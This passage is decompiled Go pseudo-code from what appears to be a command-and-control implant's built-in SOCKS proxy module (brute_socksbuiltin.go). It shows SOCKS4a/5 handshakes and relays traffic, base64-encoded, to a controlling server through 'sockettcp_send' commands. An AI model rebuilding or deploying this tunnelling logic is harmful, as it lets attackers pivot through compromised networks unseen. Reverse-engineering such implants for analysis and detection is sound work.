        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        void *a7,
        char a8)
{
  __int64 v8; // r14
  __int64 v9; // rax
  unsigned __int64 v10; // rbx
  __int64 v11; // rcx
  _QWORD *v12; // rax
  void *v13; // rsi
  void **v14; // r11
  __int64 *v15; // rax
  unsigned __int64 v16; // rbx
  __int64 v17; // rdx
  __int64 v18; // rax
  __int64 *v19; // rdx
  __int64 v20; // rcx
  void **v21; // r11
  __int64 v22; // rcx
  __int64 v23; // rcx
  void *v24; // rax
  void **v25; // r11
  __int64 v26; // rbx
  __int64 v27; // rax
  __int64 v28; // rax
  __int64 v29; // rax
  __int64 v30; // rax
  __int64 v31; // rax
  uint8 *v32; // rcx
  void **v33; // r11
  __int64 v34; // rax
  unsigned __int32 v35; // r8d
  __int64 v36; // rax
  __int64 v37; // rax
  uint8 *v38; // rdx
  void **v39; // r11
  __int64 v40; // rax
  uint8 *v41; // rcx
  void **v42; // r11
  __int64 v43; // rdi
  __int64 v44; // rsi
  unsigned __int32 v45; // edx
  __int64 v46; // rax
  __int64 v47; // rax
  uint8 *v48; // rcx
  void **v49; // r11
  __int64 result; // rax
  __int64 v51; // rbx
  __int64 v52; // rax
  __int64 v53; // rbx
  char v54; // bl
  unsigned __int64 v55; // rax
  __int64 v56; // rbx
  __int64 v57; // rcx
  __int64 v58; // [rsp+2h] [rbp-F8h]
  __int64 v59; // [rsp+Ah] [rbp-F0h]
  unsigned __int64 v60; // [rsp+32h] [rbp-C8h] BYREF
  __int64 v61; // [rsp+3Ah] [rbp-C0h]
  void *v62; // [rsp+42h] [rbp-B8h]
  __int64 v63; // [rsp+4Ah] [rbp-B0h]
  __int64 v64; // [rsp+52h] [rbp-A8h]
  __int64 v65; // [rsp+5Ah] [rbp-A0h]
  __int64 v66; // [rsp+62h] [rbp-98h]
  __int64 v67; // [rsp+6Ah] [rbp-90h]
  __int64 v68; // [rsp+72h] [rbp-88h]
  __int64 i; // [rsp+7Ah] [rbp-80h]
  uint8 *v70; // [rsp+82h] [rbp-78h]
  __int64 *v71; // [rsp+8Ah] [rbp-70h]
  __int128 v72; // [rsp+92h] [rbp-68h] BYREF
  __int128 v73; // [rsp+A2h] [rbp-58h] BYREF
  __int128 v74; // [rsp+B2h] [rbp-48h]
  __int128 v75; // [rsp+C2h] [rbp-38h] BYREF
  __int128 v76; // [rsp+D2h] [rbp-28h]
  __int128 v77; // [rsp+E2h] [rbp-18h]
  void *v78; // [rsp+102h] [rbp+8h]
  __int64 v79; // [rsp+102h] [rbp+8h]
  __int64 v80; // [rsp+10Ah] [rbp+10h]
  __int64 v81; // [rsp+10Ah] [rbp+10h]
  __int64 v82; // [rsp+112h] [rbp+18h]
  __int64 v83; // [rsp+112h] [rbp+18h]
  __int64 v84; // [rsp+11Ah] [rbp+20h]
  __int64 v85; // [rsp+11Ah] [rbp+20h]
  __int64 v86; // [rsp+122h] [rbp+28h]
  __int64 v87; // [rsp+12Ah] [rbp+30h]
  __int64 v88; // [rsp+12Ah] [rbp+30h]
  void *v89; // [rsp+132h] [rbp+38h]
  void *v90; // [rsp+132h] [rbp+38h]
  char v91; // [rsp+13Ah] [rbp+40h]
  char v92; // [rsp+13Ah] [rbp+40h]
  `struct { F uintptr; .autotmp_45 string }` *`p_struct { F uintptr; .autotmp_45 string }`; // 0:rax.8
  `struct { F uintptr; .autotmp_46 string }` *`p_struct { F uintptr; .autotmp_46 string }`; // 0:rax.8
  `struct { F uintptr; .autotmp_47 string }` *`p_struct { F uintptr; .autotmp_47 string }`; // 0:rax.8
  `struct { F uintptr; .autotmp_48 string }` *`p_struct { F uintptr; .autotmp_48 string }`; // 0:rax.8
  _2__QWORDs v97; // 0:kr00_16.16
  _2__QWORDs v98; // 0:kr10_16.16
  __QWORD__BYTE v99; // 0:kr40_16.16
  _2__QWORDs v100; // 0:kr50_16.16
  _2__QWORDs v101; // 0:kr60_16.16
  _2__QWORDs v102; // 0:kr70_16.16
  _2__QWORDs v103; // 0:krA0_16.16
  __QWORD__BYTE v104; // 0:krB0_16.16
  _2__QWORDs v105; // 0:krC0_16.16
  _2__QWORDs v106; // 0:krD0_16.16
  _2__QWORDs v107; // 0:kr120_16.16
  _3__QWORDs v108; // 0:kr20_24.24
  _3__QWORDs v109; // 0:kr80_24.24
  _3__QWORDs v110; // 0:krE0_24.24
  _3__QWORDs v111; // 0:kr108_24.24

  while ( (unsigned __int64)&v60 <= *(_QWORD *)(v8 + 16) )
  {
    v79 = a1;
    v81 = a2;
    v83 = a3;
    v85 = a4;
    v86 = a5;
    v88 = a6;
    v90 = a7;
    v92 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v79;
    a2 = v81;
    a3 = v83;
    a4 = v85;
    a5 = v86;
    a6 = v88;
    a7 = v90;
    a8 = v92;
  }
  v61 = a5;
  v84 = a4;
  v82 = a3;
  v78 = (void *)a1;
  v91 = a8;
  v87 = a6;
  v89 = a7;
  v80 = a2;
  v9 = main.GenNonce(a1);
  if ( v10 < 8 )
    runtime.panicSliceAlen(v9, v10, 8);
  v62 = (void *)v9;
  v11 = v9;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F0, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898F0);
    v11 = (__int64)v62;
  }
  v12 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]net.Conn`, qword_B59128, v11, 8);
  *v12 = v87;
  if ( dword_B89DB0 != 0 )
  {
    v14 = runtime.gcWriteBarrier2();
    v13 = v89;
    *v14 = v89;
    v14[1] = (void *)v12[1];
  }
  else
  {
    v13 = v89;
  }
  v12[1] = v13;
  *(_BYTE *)runtime.mapassign_faststr(&`RTYPE_map[string]bool`, qword_B59120, v62, 8) = v91;
  v15 = (__int64 *)runtime.mapassign_faststr(&`RTYPE_map[string][]string`, qword_B59118, v78, v80);
  v16 = v15[1] + 1;
  v17 = *v15;
  if ( v15[2] < v16 )
  {
    v71 = v15;
    v18 = runtime.growslice(1, &RTYPE_string);
    v19 = v71;
    v71[2] = v20;
    if ( dword_B89DB0 != 0 )
    {
      v21 = runtime.gcWriteBarrier2();
      *v21 = (void *)v18;
      v21[1] = (void *)*v19;
    }
    *v19 = v18;
    v22 = v18;
    v15 = v19;
    v17 = v22;
  }
  v15[1] = v16;
  v23 = 16 * (v16 - 1);
  *(_QWORD *)(v17 + v23 + 8) = 8;
  if ( dword_B89DB0 != 0 )
  {
    v25 = runtime.gcWriteBarrier2();
    v24 = v62;
    *v25 = v62;
    v25[1] = *(void **)(v17 + v23);
  }
  else
  {
    v24 = v62;
  }
  *(_QWORD *)(v17 + v23) = v24;
  v26 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
  if ( (_DWORD)v26 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898F0, v26);
    v24 = v62;
  }
  v75 = 0;
  v76 = 0;
  v77 = 0;
  v27 = runtime.convTstring(v24, 8);
  *(_QWORD *)&v75 = &RTYPE_string;
  *((_QWORD *)&v75 + 1) = v27;
  v28 = runtime.convTstring(v82, v84);
  *(_QWORD *)&v76 = &RTYPE_string;
  *((_QWORD *)&v76 + 1) = v28;
  v29 = runtime.convT64(v61);
  *(_QWORD *)&v77 = &RTYPE_int;
  *((_QWORD *)&v77 + 1) = v29;
  v97 = fmt.Sprintf("sockstcp_init %s %s %d", 22, &v75, 3, 3);
  v108 = main.parse_bgr_cmd(
           (__int64)"server<ALT>;<ESC>;<End>;<INS>;<F10>;<F11>;<F12>;<F13>;<F14>;<F15>;<F16>;<F17>;<F18>;<F19>;<F20>;<F21>;<F22>;<F23>;<F24>;",
           6,
           v78,
           v80,
           (const char *)v97._0,
           v97._1,
           (__int64)&unk_84C120,
           3,
           1);
  if ( LOBYTE(v108._0) == 0 )
  {
    v67 = v108._1;
    v73 = 0;
    v74 = 0;
    v30 = runtime.convTstring(v78, v80);
    *(_QWORD *)&v73 = &RTYPE_string;
    *((_QWORD *)&v73 + 1) = v30;
    v31 = runtime.convTstring(v67, v108._2);
    *(_QWORD *)&v74 = &RTYPE_string;
    *((_QWORD *)&v74 + 1) = v31;
    v98 = fmt.Sprintf("Error: [%s] => %s", 17, &v73, 2, 2);
    v61 = v98._1;
    v70 = (uint8 *)v98._0;
    `p_struct { F uintptr; .autotmp_45 string }` = (`struct { F uintptr; .autotmp_45 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_45 string }`);
    `p_struct { F uintptr; .autotmp_45 string }`->.F = (uintptr)main.socksTcpHandler.func1;
    `p_struct { F uintptr; .autotmp_45 string }`->.autotmp_45.len = v61;
    if ( dword_B89DB0 != 0 )
    {
      v33 = runtime.gcWriteBarrier1();
      v32 = v70;
      *v33 = v70;
    }
    else
    {
      v32 = v70;
    }
    `p_struct { F uintptr; .autotmp_45 string }`->.autotmp_45.str = v32;
    runtime.newproc(`p_struct { F uintptr; .autotmp_45 string }`);
  }
  v34 = runtime.makeslice(&RTYPE_uint8, 0x10000, 0x10000);
  for ( i = v34; ; v34 = i )
  {
    v111 = ((_3__QWORDs (__golang *)(void *, __int64, __int64, __int64))*(_QWORD *)(v87 + 40))(
             v89,
             v34,
             0x10000,
             0x10000);
    v55 = v111._0;
    v56 = v111._1;
    v57 = v111._2;
    if ( v111._0 > 0 )
    {
      v60 = v111._0;
      v68 = v111._2;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F0, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898F0);
      v99 = runtime.mapaccess2_faststr(&`RTYPE_map[string]string`, qword_B59138, v62, 8);
      v52 = v99._0;
      LOBYTE(v53) = v99._1;
      v64 = *(_QWORD *)v99._0;
      v59 = *(_QWORD *)(v99._0 + 8LL);
      v35 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
      if ( v35 != 0 )
      {
        v52 = `sync.(*Mutex).unlockSlow`(&stru_B898F0, v35);
        v53 = (unsigned __int8)v99._1;
      }
      if ( (_BYTE)v53 != 0 )
      {
        if ( v60 > 0x10000 )
          runtime.panicSliceAcap(v52, v53, v60);
        v100 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, i, v60, 0x10000);
        v101 = runtime.concatstring4(0, "sockettcp_send ", 15, v64, v59, &unk_910A68, 1, v100._0, v100._1);
        v109 = main.parse_bgr_cmd(
                 (__int64)"server<ALT>;<ESC>;<End>;<INS>;<F10>;<F11>;<F12>;<F13>;<F14>;<F15>;<F16>;<F17>;<F18>;<F19>;<F20>;<F21>;<F22>;<F23>;<F24>;",
                 6,
                 v78,
                 v80,
                 (const char *)v101._0,
                 v101._1,
                 (__int64)&unk_84C120,
                 3,
                 1);
        if ( LOBYTE(v109._0) == 0 )
        {
          v66 = v109._1;
          v73 = 0;
          v74 = 0;
          v36 = runtime.convTstring(v78, v80);
          *(_QWORD *)&v73 = &RTYPE_string;
          *((_QWORD *)&v73 + 1) = v36;
          v37 = runtime.convTstring(v66, v109._2);
          *(_QWORD *)&v74 = &RTYPE_string;
          *((_QWORD *)&v74 + 1) = v37;
          v102 = fmt.Sprintf("Error: [%s] => %s", 17, &v73, 2, 2);
          v61 = v102._1;
          v70 = (uint8 *)v102._0;
          `p_struct { F uintptr; .autotmp_46 string }` = (`struct { F uintptr; .autotmp_46 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_46 string }`);
          `p_struct { F uintptr; .autotmp_46 string }`->.F = (uintptr)main.socksTcpHandler.func2;
          `p_struct { F uintptr; .autotmp_46 string }`->.autotmp_46.len = v61;
          if ( dword_B89DB0 != 0 )
          {
            v39 = runtime.gcWriteBarrier1();
            v38 = v70;
            *v39 = v70;
          }
          else
          {
            v38 = v70;
          }
          `p_struct { F uintptr; .autotmp_46 string }`->.autotmp_46.str = v38;
          runtime.newproc(`p_struct { F uintptr; .autotmp_46 string }`);
        }
      }
      v55 = v60;
      v57 = v68;
      v56 = v111._1;
    }
    if ( v56 != 0 )
      break;
    if ( v55 == 0 )
      goto LABEL_44;
  }
  v107 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v56 + 24))(v57);
  v72 = 0;
  v40 = runtime.convTstring(v107._0, v107._1);
  *(_QWORD *)&v72 = &RTYPE_string;
  *((_QWORD *)&v72 + 1) = v40;
  v103 = fmt.Sprintf("Error reading socks5 proxyclient %s", 35, &v72, 1, 1);
  v61 = v103._1;
  v70 = (uint8 *)v103._0;
  `p_struct { F uintptr; .autotmp_47 string }` = (`struct { F uintptr; .autotmp_47 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_47 string }`);
  `p_struct { F uintptr; .autotmp_47 string }`->.F = (uintptr)main.socksTcpHandler.func3;
  `p_struct { F uintptr; .autotmp_47 string }`->.autotmp_47.len = v61;
  if ( dword_B89DB0 != 0 )
  {
    v42 = runtime.gcWriteBarrier1();
    v41 = v70;
    *v42 = v70;
  }
  else
  {
    v41 = v70;
  }
  `p_struct { F uintptr; .autotmp_47 string }`->.autotmp_47.str = v41;
  runtime.newproc(`p_struct { F uintptr; .autotmp_47 string }`);
LABEL_44:
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F0, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898F0);
  v104 = runtime.mapaccess2_faststr(&`RTYPE_map[string]string`, qword_B59138, v62, 8);
  v54 = v104._1;
  v43 = *(_QWORD *)v104._0;
  v44 = *(_QWORD *)(v104._0 + 8LL);
  v45 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
  if ( v45 != 0 )
  {
    v58 = v44;
    v63 = v43;
    `sync.(*Mutex).unlockSlow`(&stru_B898F0, v45);
    v54 = v104._1;
    v44 = v58;
    v43 = v63;
  }
  if ( v54 != 0 )
  {
    v105 = runtime.concatstring2(0, "sockettcp_send ", 15, v43, v44);
    v110 = main.parse_bgr_cmd(
             (__int64)"server<ALT>;<ESC>;<End>;<INS>;<F10>;<F11>;<F12>;<F13>;<F14>;<F15>;<F16>;<F17>;<F18>;<F19>;<F20>;<F21>;<F22>;<F23>;<F24>;",
             6,
             v78,
             v80,
             (const char *)v105._0,
             v105._1,
             (__int64)&unk_84C120,
             3,
             1);
    if ( LOBYTE(v110._0) == 0 )
    {
      v65 = v110._1;
      v73 = 0;
      v74 = 0;
      v46 = runtime.convTstring(v78, v80);
      *(_QWORD *)&v73 = &RTYPE_string;
      *((_QWORD *)&v73 + 1) = v46;
      v47 = runtime.convTstring(v65, v110._2);
      *(_QWORD *)&v74 = &RTYPE_string;
      *((_QWORD *)&v74 + 1) = v47;
      v106 = fmt.Sprintf("Error: [%s] => %s", 17, &v73, 2, 2);
      v61 = v106._1;
      v70 = (uint8 *)v106._0;
      `p_struct { F uintptr; .autotmp_48 string }` = (`struct { F uintptr; .autotmp_48 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_48 string }`);
      `p_struct { F uintptr; .autotmp_48 string }`->.F = (uintptr)main.socksTcpHandler.func4;
      `p_struct { F uintptr; .autotmp_48 string }`->.autotmp_48.len = v61;
      if ( dword_B89DB0 != 0 )
      {
        v49 = runtime.gcWriteBarrier1();
        v48 = v70;
        *v49 = v70;
      }
      else
      {
        v48 = v70;
      }
      `p_struct { F uintptr; .autotmp_48 string }`->.autotmp_48.str = v48;
      runtime.newproc(`p_struct { F uintptr; .autotmp_48 string }`);
    }
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F0, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898F0);
  runtime.mapdelete_faststr(&`RTYPE_map[string]bool`, qword_B59120, v62, 8);
  runtime.mapdelete_faststr(&`RTYPE_map[string]net.Conn`, qword_B59128, v62, 8);
  runtime.mapdelete_faststr(&`RTYPE_map[string]string`, qword_B59138, v62, 8);
  result = runtime.mapdelete_faststr(&`RTYPE_map[string][]string`, qword_B59118, v78, v80);
  v51 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
  if ( (_DWORD)v51 != 0 )
    return `sync.(*Mutex).unlockSlow`(&stru_B898F0, v51);
  return result;
}


/* ---- main.socksTcpHandler.func1  @ ./brute_socksbuiltin.go:170  ---- */


/* ---- main.socksTcpHandler.func2  @ ./brute_socksbuiltin.go:184  ---- */


/* ---- main.socksTcpHandler.func3  @ ./brute_socksbuiltin.go:190  ---- */


/* ---- main.socksTcpHandler.func4  @ ./brute_socksbuiltin.go:198  ---- */


/* ---- main.tunnelSocks4a  @ ./brute_socksbuiltin.go:212  ---- */
// main.tunnelSocks4a
void __golang main.tunnelSocks4a(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        void *a7,
        char a8,
        int a9)
{
  __int64 v9; // r14
  __int128 v10; // xmm15
  __int64 v11; // rax
  __int64 v12; // rbx
  char *v13; // rdx
  char *v14; // r9
  char *v15; // r10
  __int64 v16; // r11
  __int64 v17; // rax
  __int64 v18; // rax
  __int64 v19; // rax
  __int64 v20; // rbx
  unsigned __int64 v21; // [rsp+20h] [rbp-C8h]
  __int16 v22; // [rsp+46h] [rbp-A2h]
  unsigned __int64 v23; // [rsp+48h] [rbp-A0h]
  __int64 v24; // [rsp+50h] [rbp-98h]
  __int64 v25; // [rsp+58h] [rbp-90h]
  __int64 v26; // [rsp+60h] [rbp-88h]
  __int64 v27; // [rsp+68h] [rbp-80h]
  _QWORD v28[2]; // [rsp+70h] [rbp-78h] BYREF
  __int128 v29; // [rsp+80h] [rbp-68h] BYREF
  __int128 v30; // [rsp+90h] [rbp-58h]
  _QWORD v31[9]; // [rsp+A0h] [rbp-48h] BYREF
  __int64 v32; // [rsp+F0h] [rbp+8h]
  __int64 v33; // [rsp+F0h] [rbp+8h]
  __int64 v34; // [rsp+F0h] [rbp+8h]
  __int64 v35; // [rsp+F8h] [rbp+10h]
  __int64 v36; // [rsp+F8h] [rbp+10h]
  __int64 v37; // [rsp+100h] [rbp+18h]
  __int64 v38; // [rsp+100h] [rbp+18h]
  __int64 v39; // [rsp+108h] [rbp+20h]
  __int64 v40; // [rsp+110h] [rbp+28h]
  __int64 v41; // [rsp+118h] [rbp+30h]
  __int64 v42; // [rsp+118h] [rbp+30h]
  __int64 v43; // [rsp+118h] [rbp+30h]
  void *v44; // [rsp+120h] [rbp+38h]
  void *v45; // [rsp+120h] [rbp+38h]
  void *v46; // [rsp+120h] [rbp+38h]
  char v47; // [rsp+128h] [rbp+40h]
  _2__QWORDs v48; // 0:kr00_16.16
  _2__QWORDs v49; // 0:kr10_16.16
  _2__QWORDs v50; // 0:kr20_16.16
  _2__QWORDs v51; // 0:kr30_16.16
  _2__QWORDs v52; // 0:kr40_16.16

  while ( 1 )
  {
    v10 = 0;
    if ( (unsigned __int64)&v29 > *(_QWORD *)(v9 + 16) )
      break;
    v34 = a1;
    v36 = a2;
    v38 = a3;
    v39 = a4;
    v40 = a5;
    v43 = a6;
    v46 = a7;
    v47 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v34;
    a2 = v36;
    a3 = v38;
    a4 = v39;
    a5 = v40;
    a6 = v43;
    a7 = v46;
    a8 = v47;
  }
  v32 = a1;
  v37 = a3;
  v41 = a6;
  v44 = a7;
  if ( a4 >= 8 )
  {
    v33 = a1;
    v45 = a7;
    v35 = a2;
    v42 = a6;
    v22 = *(_WORD *)(a3 + 2);
    if ( a8 == 0 )
    {
      v13 = (char *)&unk_B2D6C0 + 8 * *(unsigned __int8 *)(a3 + 4);
      v14 = (char *)&unk_B2D6C0 + 8 * *(unsigned __int8 *)(a3 + 5);
      v15 = (char *)&unk_B2D6C0 + 8 * *(unsigned __int8 *)(a3 + 6);
      v16 = *(unsigned __int8 *)(a3 + 7);
      v31[0] = &RTYPE_uint8;
      v31[1] = v13;
      v31[2] = &RTYPE_uint8;
      v31[3] = v14;
      v31[4] = &RTYPE_uint8;
      v31[5] = v15;
      v31[6] = &RTYPE_uint8;
      v31[7] = (char *)&unk_B2D6C0 + 8 * v16;
      v49 = fmt.Sprintf("%d.%d.%d.%d", 11, v31, 4, 4);
      v19 = v49._0;
      v20 = v49._1;
LABEL_9:
      v25 = v20;
      v27 = v19;
      v51 = ((_2__QWORDs (__golang *)(void *))*(_QWORD *)(v42 + 48))(v45);
      v52 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v51._0 + 32LL))(v51._1);
      v29 = v10;
      v30 = v10;
      v28[0] = &RTYPE_string;
      v28[1] = runtime.convTstring(v52._0, v52._1);
      v17 = runtime.convTstring(v27, v25);
      *(_QWORD *)&v29 = &RTYPE_string;
      *((_QWORD *)&v29 + 1) = v17;
      v24 = (unsigned __int16)__builtin_rotateleft16(v22, 8);
      v18 = runtime.convT64(v24);
      *(_QWORD *)&v30 = &RTYPE_int;
      *((_QWORD *)&v30 + 1) = v18;
      v50 = fmt.Sprintf("Socks4 request %v->-%s:%d", 25, v28, 3, 3);
      main.socks_telemetry_logger(v50._0, v50._1);
      main.socksTcpHandler(v33, v35, v27, v25, v24, v42, v45, 0);
      return;
    }
    if ( a4 >= 9 )
    {
      v23 = a5 - 9;
      v26 = a3 + (((9 - a5) >> 63) & 9);
      v11 = `internal/bytealg.IndexByte`(v26, a2, (int)a4 - 9, a4, a5, a6, (_DWORD)a7, a8, a9, v26, a4 - 9, a5 - 9, 0);
      v10 = 0;
      if ( v21 > v23 )
        runtime.panicSliceAcap(v11, v12);
      v48 = runtime.slicebytetostring(0, v26);
      v19 = v48._0;
      v20 = v48._1;
      goto LABEL_9;
    }
  }
}


/* ---- main.socks5Handshake  @ ./brute_socksbuiltin.go:233  ---- */
// main.socks5Handshake
__int64 __golang main.socks5Handshake(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5, __int64 a6)
{
  __int64 v6; // r14
  bool v7; // dl
  __int64 v8; // rcx
  __int64 v9; // rcx
  __int64 v10; // rsi
  unsigned __int64 v11; // rdi
  _BYTE *v12; // rdx
  char v13; // al
  char v14; // al
  __int64 v15; // rax
  __int64 v17; // rax
  __int64 v18; // rax
  bool v19; // [rsp+1h] [rbp-31h]
  __int64 v20; // [rsp+2h] [rbp-30h]
  _BYTE *v21; // [rsp+Ah] [rbp-28h]
  _BYTE *v22; // [rsp+12h] [rbp-20h]
  _QWORD v23[2]; // [rsp+1Ah] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+32h] [rbp+0h] BYREF
  __int64 v25; // [rsp+3Ah] [rbp+8h]
  __int64 v26; // [rsp+3Ah] [rbp+8h]
  __int64 v27; // [rsp+42h] [rbp+10h]
  __int64 v28; // [rsp+42h] [rbp+10h]
  __int64 v29; // [rsp+4Ah] [rbp+18h]
  __int64 v30; // [rsp+4Ah] [rbp+18h]
  __int64 v31; // [rsp+52h] [rbp+20h]
  __int64 v32; // [rsp+52h] [rbp+20h]
  __int64 v33; // [rsp+5Ah] [rbp+28h]
  __int64 v34; // [rsp+5Ah] [rbp+28h]
  __int64 v35; // [rsp+62h] [rbp+30h]
  __int64 v36; // [rsp+62h] [rbp+30h]
  `[2]uint8` *`p_[2]uint8`; // 0:rax.8
  `[2]uint8` *v38; // 0:rax.8
  `[2]uint8` *v39; // 0:rax.8
  _2__QWORDs v40; // 0:kr00_16.16
  _2__QWORDs v41; // 0:kr10_16.16
  _2__QWORDs v42; // 0:kr20_16.16
  _2__QWORDs v43; // 0:kr30_16.16
  _2__QWORDs v44; // 0:kr40_16.16
  _2__QWORDs v45; // 0:kr50_16.16
  _2__QWORDs v46; // 0:kr80_16.16
  _2__QWORDs v47; // 0:kr90_16.16
  _2__QWORDs v48; // 0:krA0_16.16
  _2__QWORDs v49; // 0:krB0_16.16
  _3__QWORDs v50; // 0:kr60_24.24
  _3__QWORDs v51; // 0:krC0_24.24

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v6 + 16) )
  {
    v26 = a1;
    v28 = a2;
    v30 = a3;
    v32 = a4;
    v34 = a5;
    v36 = a6;
    runtime.morestack_noctxt(a1);
    a1 = v26;
    a2 = v28;
    a3 = v30;
    a4 = v32;
    a5 = v34;
    a6 = v36;
  }
  v31 = a4;
  v33 = a5;
  v35 = a6;
  v29 = a3;
  v7 = a4 != 0 && a6 != 0;
  v27 = a2;
  v25 = a1;
  v19 = v7;
  v44 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(a1 + 48))(a2);
  v45 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v44._0 + 32LL))(v44._1);
  v23[0] = &RTYPE_string;
  v23[1] = runtime.convTstring(v45._0, v45._1);
  v40 = fmt.Sprintf("Socks5 client (%v) connected", 28, v23, 1, 1);
  main.socks_telemetry_logger(v40._0, v40._1);
  `p_[2]uint8` = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)`p_[2]uint8` = 5;
  if ( v19 )
  {
    `p_[2]uint8` = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
    *(_WORD *)`p_[2]uint8` = 517;
  }
  v50 = ((_3__QWORDs (__golang *)(__int64, uint8 *, __int64, __int64))*(_QWORD *)(v25 + 80))(
          v27,
          (uint8 *)`p_[2]uint8`,
          2,
          2);
  if ( v50._1 != 0 )
  {
    v46 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v50._1 + 24LL))(v50._2);
    *(_OWORD *)v23 = 0;
    v18 = runtime.convTstring(v46._0, v46._1);
    v23[0] = &RTYPE_string;
    v23[1] = v18;
    v43 = fmt.Sprintf("Socks5 client error: %s", 23, v23, 1, 1);
    main.socks_telemetry_logger(v43._0, v43._1);
    return 0;
  }
  else if ( v19 )
  {
    v22 = (_BYTE *)runtime.makeslice(&RTYPE_uint8, 1024, 1024);
    v47 = ((_2__QWORDs (__golang *)(__int64, _BYTE *, __int64, __int64))*(_QWORD *)(v25 + 40))(v27, v22, 1024, 1024);
    if ( v47._0 <= 0 )
    {
      if ( v47._1 != 0 )
      {
        v48 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v47._1 + 24LL))(v8);
        *(_OWORD *)v23 = 0;
        v17 = runtime.convTstring(v48._0, v48._1);
        v23[0] = &RTYPE_string;
        v23[1] = v17;
        v42 = fmt.Sprintf("Socks5 client disconnected: %s", 30, v23, 1, 1);
        main.socks_telemetry_logger(v42._0, v42._1);
      }
      return 0;
    }
    else if ( *v22 == 1 )
    {
      v9 = (unsigned __int8)v22[1];
      if ( (unsigned __int64)(v9 + 2) < 2 )
        runtime.panicSliceB(2, v47._1);
      v10 = (unsigned __int8)v22[v9 + 2];
      v11 = v9 + v10 + 3;
      if ( v11 > 0x400 )
        runtime.panicSliceAcap(v22, v47._1);
      if ( v11 < v9 + 3 )
        runtime.panicSliceB(v9 + 3, v47._1);
      v12 = &v22[((v9 - 1021) >> 63) & (v9 + 3)];
      if ( v31 == v9 )
      {
        v21 = &v22[((v9 - 1021) >> 63) & (v9 + 3)];
        v20 = (unsigned __int8)v22[v9 + 2];
        v13 = runtime.memequal(v22 + 2, v29, v9);
        v12 = v21;
        v10 = v20;
      }
      else
      {
        v13 = 0;
      }
      if ( v13 != 0 )
      {
        if ( v35 == v10 )
          v14 = runtime.memequal(v12, v33, v10);
        else
          v14 = 0;
      }
      else
      {
        v14 = 0;
      }
      if ( v14 != 0 )
      {
        runtime.newproc(off_895780);
        v38 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
        *(_WORD *)v38 = 1;
        v51 = ((_3__QWORDs (__golang *)(__int64, uint8 *, __int64))*(_QWORD *)(v25 + 80))(v27, (uint8 *)v38, 2);
        if ( v51._1 != 0 )
        {
          v49 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v51._1 + 24LL))(v51._2);
          *(_OWORD *)v23 = 0;
          v15 = runtime.convTstring(v49._0, v49._1);
          v23[0] = &RTYPE_string;
          v23[1] = v15;
          v41 = fmt.Sprintf("Socks5 client disconnected: %s", 30, v23, 1, 1);
          main.socks_telemetry_logger(v41._0, v41._1);
          return 0;
        }
        else
        {
          return 1;
        }
      }
      else
      {
        v39 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
        *(_WORD *)v39 = 257;
        (*(void (__golang **)(__int64, uint8 *, __int64))(v25 + 80))(v27, (uint8 *)v39, 2);
        return 0;
      }
    }
    else
    {
      return 0;
    }
  }
  else
  {
    return 1;
  }
}


/* ---- main.socks5Handshake.func1  @ ./brute_socksbuiltin.go:271  ---- */
// main.socks5Handshake.func1
__int64 __golang main.socks5Handshake.func1(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.socks_telemetry_logger((__int64)"Socks5 client authentication success", 36);
}


/* ---- main.socksProxyHandler  @ ./brute_socksbuiltin.go:292  ---- */
// main.socksProxyHandler
__int64 __golang main.socksProxyHandler(
        void *a1,
        __int64 a2,
        __int64 a3,
        void *a4,
        _WORD *a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9,
        __int64 a10,
        __int64 a11)
{
  __int64 v11; // r14
  __int64 v12; // rax
  __int64 v13; // rbx
  _BYTE *v14; // r12
